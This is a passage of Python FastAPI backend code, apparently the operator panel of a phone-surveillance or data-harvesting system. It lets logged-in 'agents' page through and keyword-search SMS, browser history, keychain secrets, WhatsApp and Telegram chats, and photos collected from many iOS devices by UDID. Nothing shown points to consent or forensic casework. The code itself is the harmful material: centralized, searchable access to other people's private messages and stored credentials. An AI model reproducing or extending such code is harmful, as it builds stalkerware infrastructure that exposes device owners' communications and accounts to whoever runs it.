            d = os.path.join(_UPLOAD_DIR, dev.device_udid)
            if os.path.isdir(d):
                targets = [(device_id, dev.device_udid, d)]
    else:
        targets = list(_iter_device_dirs(db, _agent))
    for did, udid, dev_dir in targets:
        sms_path = os.path.join(dev_dir, "sms.db")
        items = sp.parse_sms(sms_path)
        for s in items:
            s["device_id"] = did
            s["device_udid"] = udid
        all_sms.extend(items)
    if keyword:
        kw = keyword.lower()
        all_sms = [s for s in all_sms if kw in (s.get("address") or "").lower() or kw in (s.get("text") or "").lower()]
    all_sms.sort(key=lambda x: x.get("date") or "", reverse=True)
    total = len(all_sms)
    start = (page - 1) * page_size
    return success(data={"total": total, "list": all_sms[start:start + page_size]})


# ── 全局浏览器历史 ──
@global_router.get("/browser")
def global_browser(
    db: Session = Depends(get_db),
    page: int = Query(1, ge=1),
    page_size: int = Query(50, ge=1, le=200),
    device_id: int = Query(None),
    keyword: str = Query(None),
    _agent=Depends(get_current_agent),
):
    all_history = []
    targets = []
    if device_id:
        dev = db.query(Device).filter(Device.id == device_id).first()
        if dev and dev.device_udid:
            d = os.path.join(_UPLOAD_DIR, dev.device_udid)
            if os.path.isdir(d):
                targets = [(device_id, dev.device_udid, d)]
    else:
        targets = list(_iter_device_dirs(db, _agent))
    for did, udid, dev_dir in targets:
        hist_path = os.path.join(dev_dir, "History.db")
        items = sp.parse_browser_history(hist_path)
        for h in items:
            h["device_id"] = did
            h["device_udid"] = udid
        all_history.extend(items)
    if keyword:
        kw = keyword.lower()
        all_history = [h for h in all_history if kw in (h.get("url") or "").lower() or kw in (h.get("title") or "").lower()]
    all_history.sort(key=lambda x: x.get("visit_time") or "", reverse=True)
    total = len(all_history)
    start = (page - 1) * page_size
    return success(data={"total": total, "list": all_history[start:start + page_size]})


# ── 全局 Keychain ──
@global_router.get("/keychain")
def global_keychain(
    db: Session = Depends(get_db),
    page: int = Query(1, ge=1),
    page_size: int = Query(50, ge=1, le=200),
    device_id: int = Query(None),
    keyword: str = Query(None),
    _agent=Depends(get_current_agent),
):
    all_kc = []
    targets = []
    if device_id:
        dev = db.query(Device).filter(Device.id == device_id).first()
        if dev and dev.device_udid:
            d = os.path.join(_UPLOAD_DIR, dev.device_udid)
            if os.path.isdir(d):
                targets = [(device_id, dev.device_udid, d)]
    else:
        targets = list(_iter_device_dirs(db, _agent))
    for did, udid, dev_dir in targets:
        items = sp.parse_keychain(dev_dir)
        for k in items:
            k["device_id"] = did
            k["device_udid"] = udid
        all_kc.extend(items)
    if keyword:
        kw = keyword.lower()
        all_kc = [k for k in all_kc if kw in (k.get("service") or "").lower() or kw in (k.get("account") or "").lower() or kw in (k.get("data") or "").lower()]
    total = len(all_kc)
    start = (page - 1) * page_size
    return success(data={"total": total, "list": all_kc[start:start + page_size]})


# ── 全局 WhatsApp ──
@global_router.get("/whatsapp")
def global_whatsapp(
    db: Session = Depends(get_db),
    page: int = Query(1, ge=1),
    page_size: int = Query(50, ge=1, le=200),
    device_id: int = Query(None),
    keyword: str = Query(None),
    _agent=Depends(get_current_agent),
):
    all_wa = []
    targets = []
    if device_id:
        dev = db.query(Device).filter(Device.id == device_id).first()
        if dev and dev.device_udid:
            d = os.path.join(_UPLOAD_DIR, dev.device_udid)
            if os.path.isdir(d):
                targets = [(device_id, dev.device_udid, d)]
    else:
        targets = list(_iter_device_dirs(db, _agent))
    for did, udid, dev_dir in targets:
        chats = sp.parse_whatsapp(dev_dir)
        for chat in chats:
            chat["device_id"] = did
            chat["device_udid"] = udid
        all_wa.extend(chats)
    if keyword:
        kw = keyword.lower()
        all_wa = [c for c in all_wa if kw in (c.get("contact") or "").lower() or kw in str(c.get("messages") or "").lower()]
    total = len(all_wa)
    start = (page - 1) * page_size
    return success(data={"total": total, "list": all_wa[start:start + page_size]})


# ── 全局 Telegram ──
@global_router.get("/telegram")
def global_telegram(
    db: Session = Depends(get_db),
    page: int = Query(1, ge=1),
    page_size: int = Query(50, ge=1, le=200),
    device_id: int = Query(None),
    keyword: str = Query(None),
    _agent=Depends(get_current_agent),
):
    all_tg = []
    targets = []
    if device_id:
        dev = db.query(Device).filter(Device.id == device_id).first()
        if dev and dev.device_udid:
            d = os.path.join(_UPLOAD_DIR, dev.device_udid)
            if os.path.isdir(d):
                targets = [(device_id, dev.device_udid, d)]
    else:
        targets = list(_iter_device_dirs(db, _agent))
    for did, udid, dev_dir in targets:
        items = sp.parse_telegram(dev_dir)
        for t in items:
            t["device_id"] = did
            t["device_udid"] = udid
        all_tg.extend(items)
    if keyword:
        kw = keyword.lower()
        all_tg = [t for t in all_tg if kw in str(t).lower()]
    total = len(all_tg)
    start = (page - 1) * page_size
    return success(data={"total": total, "list": all_tg[start:start + page_size]})


# ── 全局相册 ──
@global_router.get("/photos")
def global_photos(
    page: int = Query(1, ge=1),
    page_size: int = Query(30, ge=1, le=200),
    udid: str = Query(None),
    start_date: str = Query(None),
    end_date: str = Query(None),
    db: Session = Depends(get_db),
    _agent=Depends(get_current_agent),
):
    """全局相册 - 从 uploaded_images 表查询"""
    q = db.query(UploadedImage)
    if udid:
        dev = db.query(Device).filter(Device.device_udid == udid).first()
        if dev:
            q = q.filter(UploadedImage.device_id == dev.id)
        else:
            return success(data={"list": [], "total": 0})
    total = q.count()
    items = q.order_by(UploadedImage.id.desc()).offset((page - 1) * page_size).limit(page_size).all()
    # 统计
    from datetime import date as _date
    today = _date.today()
    device_count = db.query(func.count(func.distinct(UploadedImage.device_id))).scalar() or 0
    today_count = db.query(func.count(UploadedImage.id)).filter(
        func.date(UploadedImage.created_at) == today
    ).scalar() or 0

    return success(data={
        "list": [
            {
                "id": i.id,
                "device_id": i.device_id,
                "filename": i.filename,
                "file_path": i.file_path,
                "mime_type": i.mime_type,
                "file_size": i.file_size,
                "source_api": i.source_api,
                "source_field": i.source_field,
                "created_at": str(i.created_at) if i.created_at else None,
            }
            for i in items
        ],
        "total": total,
        "device_count": device_count,
        "today_count": today_count,
    })
